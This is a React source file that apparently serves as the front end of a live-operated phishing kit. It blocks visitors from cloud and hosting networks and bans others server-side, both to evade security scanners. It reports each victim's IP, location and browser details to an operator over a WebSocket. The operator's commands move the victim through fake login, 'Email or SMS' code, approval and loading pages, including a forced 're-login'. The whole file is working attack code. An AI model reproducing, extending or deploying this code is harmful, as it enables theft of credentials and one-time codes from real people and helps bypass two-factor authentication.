import "./App.css";

import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";

import { Routes, Route, useNavigate } from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Captcha from "./components/captcha";
import Approve from "./components/approve";
import Login from "./components/login";
import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import { WS_URL, URL, VERSION, stage } from "./config";

const API_CLIENT = new API(URL);

/* =========================================================
 * STORAGE KEYS
 * ======================================================= */

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
  CLIENT_LANGUAGE: "client_language",
};

/* =========================================================
 * ROUTES
 * ======================================================= */

const ROUTES = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["captcha", Captcha],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
  ["login", Login],
];

/* =========================================================
 * REDIRECTS
 * ======================================================= */

const SHADOW_REDIRECTS = {
  done: "done",
  auth: "auth",
  approve: "approve",
};

/* =========================================================
 * BANNED ASN
 * ======================================================= */

const BANNED_ASNS = new Set([
  //Facebook
  32934,
  // AWS
  16509, 14618,
  // Google Cloud / Google
  15169, 396982, 36040, 36492,
  // Microsoft Azure
  8075,
  // Oracle Cloud
  31898, 13904,
  // Alibaba Cloud
  45102, 37963,
  // Tencent Cloud
  132203, 45090,
  // IBM Cloud / SoftLayer
  36351,
  // DigitalOcean
  14061,
  // Akamai / Linode
  63949, 20940,
  // OVH
  16276,
  // Hetzner
  24940,
  // Vultr
  20473,
  // IONOS
  8560,
  // Scaleway / Online
  12876,
  // UpCloud
  202018, 20804, 25697,
  // Rackspace
  27357,
  // Leaseweb
  60781, 30633, 28753, 28573, 205544,
  // Contabo
  51167,
  // M247
  9009, 204957,
  // Clouvider
  62240,
  // Colocation / Datacenter
  36352, 36024, 21769, 401152, 396073, 58182, 43641,
  // Hostinger
  47583,
  // GoDaddy
  26496,
  // Namecheap
  22612,
  // Bluehost / Unified Layer
  46606,
  // Performive
  46562, 395954,
  // Wholesale Internet
  32097,
  // CNSERVERS
  40065,
  // Private Layer
  51852,
  // Latitude.sh
  46573,
  // FlokiNET
  63018,
  // Global Frag
  63023,
  // Fastly
  54113,
  // CDN77
  60068,
  // KeyCDN
  22207,
  // StackPath
  33438,
  23688, //spam client
]);

/* =========================================================
 * HELPERS
 * ======================================================= */

const normalizeAsn = (asn) => {
  if (typeof asn === "number") {
    return Number.isFinite(asn) ? asn : null;
  }
  if (typeof asn !== "string") {
    return null;
  }
  const match = asn.match(/\d+/);
  if (!match) {
    return null;
  }
  const value = Number(match[0]);
  return Number.isFinite(value) ? value : null;
};

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);
  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;
    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }
  return clientId;
};

const getStoredSessionId = () => {
  return localStorage.getItem(STORAGE.SESSION_ID) || "";
};

const saveSessionId = (id) => {
  if (id) {
    localStorage.setItem(STORAGE.SESSION_ID, id);
  }
};

const getClientInfo = (data) => ({
  ip: data?.ip ?? "",
  city: data?.city ?? "",
  agent: navigator.userAgent ?? "",
  organization: data?.organization ?? "",
  countryCode: data?.country_code ?? "",
  countryName: data?.country ?? "",
  language: navigator.language ?? "",
  timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || data?.timezone || "",
});

const isValidRoute = () => {
  const pathname = window.location.pathname;
  return ROUTES.some(([path]) => {
    const routePath = `${stage}${path}`;
    if (pathname === routePath) return true;
    if (routePath.endsWith("/") && pathname === routePath.slice(0, -1)) return true;
    return false;
  });
};

/* =========================================================
 * APP COMPONENT
 * ======================================================= */

function App() {
  const navigate = useNavigate();
  const [routeKeys, setRouteKeys] = useState({});
  const [, setID] = useState("");

  // Refs
  const socketRef = useRef(null);
  const reconnectRef = useRef(null);
  const mountedRef = useRef(true);
  const wsStartedRef = useRef(false);
  const navigateRef = useRef(navigate);

  const clientInfoRef = useRef({
    ip: "",
    city: "",
    agent: "",
    organization: "",
    countryCode: "",
    countryName: "",
    language: "",
    timezone: "",
  });

  const sessionRef = useRef(getStoredSessionId());

  // States
  const [validated, setValidated] = useState(false);
  const [ws, setWS] = useState(null);
  const [sessionID, setSessionID] = useState(getStoredSessionId());
  const [settings] = useState([]);
  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  // Navigation handlers
  useEffect(() => {
    navigateRef.current = navigate;
  }, [navigate]);

  const navigateTo = useCallback((path) => {
    navigateRef.current(path);
  }, []);

  const remountRoute = useCallback(
    (path) => {
      const pathname = path.split("?")[0];
      setRouteKeys((prev) => ({
        ...prev,
        [pathname]: (prev[pathname] || 0) + 1,
      }));
      navigateTo(pathname);
    },
    [navigateTo]
  );

  const updateAuth = useCallback((data) => {
    if (!data) return;
    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  const checkShadow = useCallback(
    async (clientId) => {
      try {
        const result = await API_CLIENT.post("api/activity/shadow", { id: clientId });

        if (result?.shadow === "ban") {
          window.location.replace("https://google.com");
          return null;
        }
        updateAuth(result);
        const redirect = SHADOW_REDIRECTS[result?.shadow];
        if (redirect) {
          remountRoute(`${stage}${redirect}`);
        }
        return result;
      } catch (error) {
        console.error("Shadow check error:", error);
        return null;
      }
    },
    [remountRoute, updateAuth]
  );

  /* =======================================================
   * INITIALIZE
   * ======================================================= */

  useEffect(() => {
    mountedRef.current = true;
    let cancelled = false;

    const initialize = async () => {
      try {
        const data = await getIPInfo();
        if (cancelled || !mountedRef.current) return;

        const asn = normalizeAsn(data?.asn);
        if (BANNED_ASNS.has(asn)) {
          window.location.replace("https://google.com");
          return;
        }

        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          remountRoute(`${stage}loading/retry`);
        }

        const clientId = getClientId();
        const shadowResult = await checkShadow(clientId);

        if (cancelled || !mountedRef.current || !shadowResult) return;

        clientInfoRef.current = getClientInfo(data);
        setValidated(true);
      } catch (error) {
        console.error("Initialization error:", error);
      }
    };

    initialize();

    return () => {
      cancelled = true;
      mountedRef.current = false;
    };
  }, [checkShadow, remountRoute]);

  /* =======================================================
   * WEBSOCKET EFFECT (Tích hợp Heartbeat, Queue, Backoff)
   * ======================================================= */

  useEffect(() => {
    if (!validated || !isValidRoute() || wsStartedRef.current) return;
    wsStartedRef.current = true;

    let disposed = false;
    let reconnectAttempts = 0;
    let heartbeatTimer = null;
    let messageQueue = [];
    const clientId = getClientId();

    const getCurrentSession = () => {
      if (sessionRef.current) return sessionRef.current;
      const stored = getStoredSessionId();
      if (stored) sessionRef.current = stored;
      return stored;
    };

    const sendMessage = (payload) => {
      const socket = socketRef.current;
      if (socket && socket.readyState === WebSocket.OPEN) {
        socket.send(JSON.stringify(payload));
      } else {
        messageQueue.push(payload);
      }
    };

    const sendCommand = () => {
      const sessionId = getCurrentSession();
      if (!sessionId) return;
      sendMessage({ cmd: "COMMAND", session_id: sessionId });
    };

    const startHeartbeat = () => {
      clearInterval(heartbeatTimer);
      heartbeatTimer = setInterval(() => {
        const socket = socketRef.current;
        if (socket && socket.readyState === WebSocket.OPEN) {
          sendMessage({ cmd: "PING" });
        }
      }, 30000);
    };

    const stopHeartbeat = () => {
      clearInterval(heartbeatTimer);
      heartbeatTimer = null;
    };

    const handleCommand = async (command) => {
      if (!command?.success) return;
      const commandData = command.data;

      if (typeof commandData === "string" && commandData.startsWith("re-login-changed-")) {
        const timeframe = commandData.replace("re-login-changed-", "").replaceAll("-", " ");
        localStorage.setItem(STORAGE.RELOGIN_TIMEFRAME, timeframe);
        remountRoute(`${stage}login`);
        return;
      }

      switch (commandData) {
        case "done":
          remountRoute(`${stage}done`);
          break;
        case "refresh":
          await checkShadow(clientId);
          break;
        case "re-login":
          localStorage.setItem(STORAGE.ERROR_LOGIN, "Please check your credentials");
          remountRoute(`${stage}form`);
          break;
        case "loading":
          localStorage.removeItem(STORAGE.LOADING_MINUTES);
          localStorage.removeItem(STORAGE.LOADING_TIMESTAMP);
          remountRoute(`${stage}loading`);
          break;
        case "loading10":
        case "loading60": {
          const minutes = commandData.replace("loading", "");
          localStorage.setItem(STORAGE.LOADING_MINUTES, minutes);
          localStorage.setItem(STORAGE.LOADING_TIMESTAMP, new Date().toISOString());
          remountRoute(`${stage}loading/retry`);
          break;
        }
        case "approve":
          remountRoute(`${stage}approve`);
          break;
        case "close":
          localStorage.setItem(STORAGE.ERROR_AUTH, "Error auth");
          remountRoute(`${stage}auth`);
          break;
        case "re-auth":
          localStorage.removeItem(STORAGE.ERROR_AUTH);
          remountRoute(`${stage}auth`);
          break;
        default:
          break;
      }
    };

    const connect = () => {
      if (disposed) return;

      const existing = socketRef.current;
      if (existing && (existing.readyState === WebSocket.OPEN || existing.readyState === WebSocket.CONNECTING)) {
        return;
      }

      const socket = new WebSocket(WS_URL, [`client-id.${clientId}`]);
      socketRef.current = socket;

      socket.onopen = () => {
        if (disposed) return;
        setWS(socket);
        reconnectAttempts = 0;
        startHeartbeat();

        const info = clientInfoRef.current;
        sendMessage({
          cmd: "AUTHORIZE",
          id: clientId,
          session_id: getCurrentSession(),
          version: VERSION,
          referrer: window.location.href,
          ...info,
        });

        while (messageQueue.length > 0) {
          const queuedMsg = messageQueue.shift();
          socket.send(JSON.stringify(queuedMsg));
        }

        sendCommand();
      };

      socket.onmessage = async (event) => {
        try {
          const response = JSON.parse(event.data);
          if (response.name === "pong") return;

          if (response.name === "authorization") {
            const data = response.data;
            if (!data) return;

            if (data.activity_id) localStorage.setItem(STORAGE.ACTIVITY_ID, data.activity_id);
            if (data.image_url) localStorage.setItem(STORAGE.IMAGE_URL, data.image_url);
            if (data.page_name) localStorage.setItem(STORAGE.PAGE_NAME, data.page_name);

            if (data.session_id) {
              sessionRef.current = data.session_id;
              saveSessionId(data.session_id);
              if (mountedRef.current) setSessionID(data.session_id);
            } else {
              const storedSession = getCurrentSession();
              if (storedSession && mountedRef.current) {
                setSessionID(storedSession);
              }
            }

            if (!data.active) {
              window.location.replace("https://google.com");
              return;
            }

            sendCommand();
            return;
          }

          if (response.name === "command") {
            await handleCommand(response);
            if (!disposed) {
              setTimeout(() => {
                if (!disposed) sendCommand();
              }, 1000);
            }
          }
        } catch (error) {
          console.error("WebSocket message error:", error);
        }
      };

      socket.onerror = (error) => {
        console.error("[WS] error:", error);
      };

      socket.onclose = () => {
        if (disposed) return;
        stopHeartbeat();
        if (socketRef.current === socket) {
          socketRef.current = null;
        }
        setWS(null);

        reconnectAttempts++;
        const baseDelay = Math.min(30000, Math.pow(2, reconnectAttempts) * 1000);
        const jitter = Math.random() * 1000;
        const delay = baseDelay + jitter;

        console.log(`[WS] Closed. Reconnecting in ${Math.round(delay)}ms (Attempt ${reconnectAttempts})...`);

        clearTimeout(reconnectRef.current);
        reconnectRef.current = setTimeout(() => {
          if (!disposed) connect();
        }, delay);
      };
    };

    connect();

    return () => {
      disposed = true;
      stopHeartbeat();
      clearTimeout(reconnectRef.current);
      reconnectRef.current = null;

      const socket = socketRef.current;
      socketRef.current = null;

      if (socket) {
        socket.onopen = null;
        socket.onmessage = null;
        socket.onerror = null;
        socket.onclose = null;
        socket.close();
      }

      setWS(null);
      wsStartedRef.current = false;
    };
  }, [validated, checkShadow, remountRoute]);

  /* =======================================================
   * COMMON PROPS
   * ======================================================= */

  const commonProps = useMemo(
    () => ({
      setID,
      ws,
      session_id: sessionID || sessionRef.current || getStoredSessionId(),
      settings,
      stage,
      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [ws, sessionID, settings, auth]
  );

  if (!validated) {
    return null;
  }

  /* =======================================================
   * RENDER ROUTES
   * ======================================================= */

  return (
    <div className="bg-white">
      <Routes>
        {ROUTES.map(([path, Component]) => {
          const fullPath = `${stage}${path}`;
          return (
            <Route
              key={path}
              path={fullPath}
              element={
                <Component
                  key={`${fullPath}-${routeKeys[fullPath] || 0}`}
                  {...commonProps}
                />
              }
            />
          );
        })}
      </Routes>
    </div>
  );
}

export default App;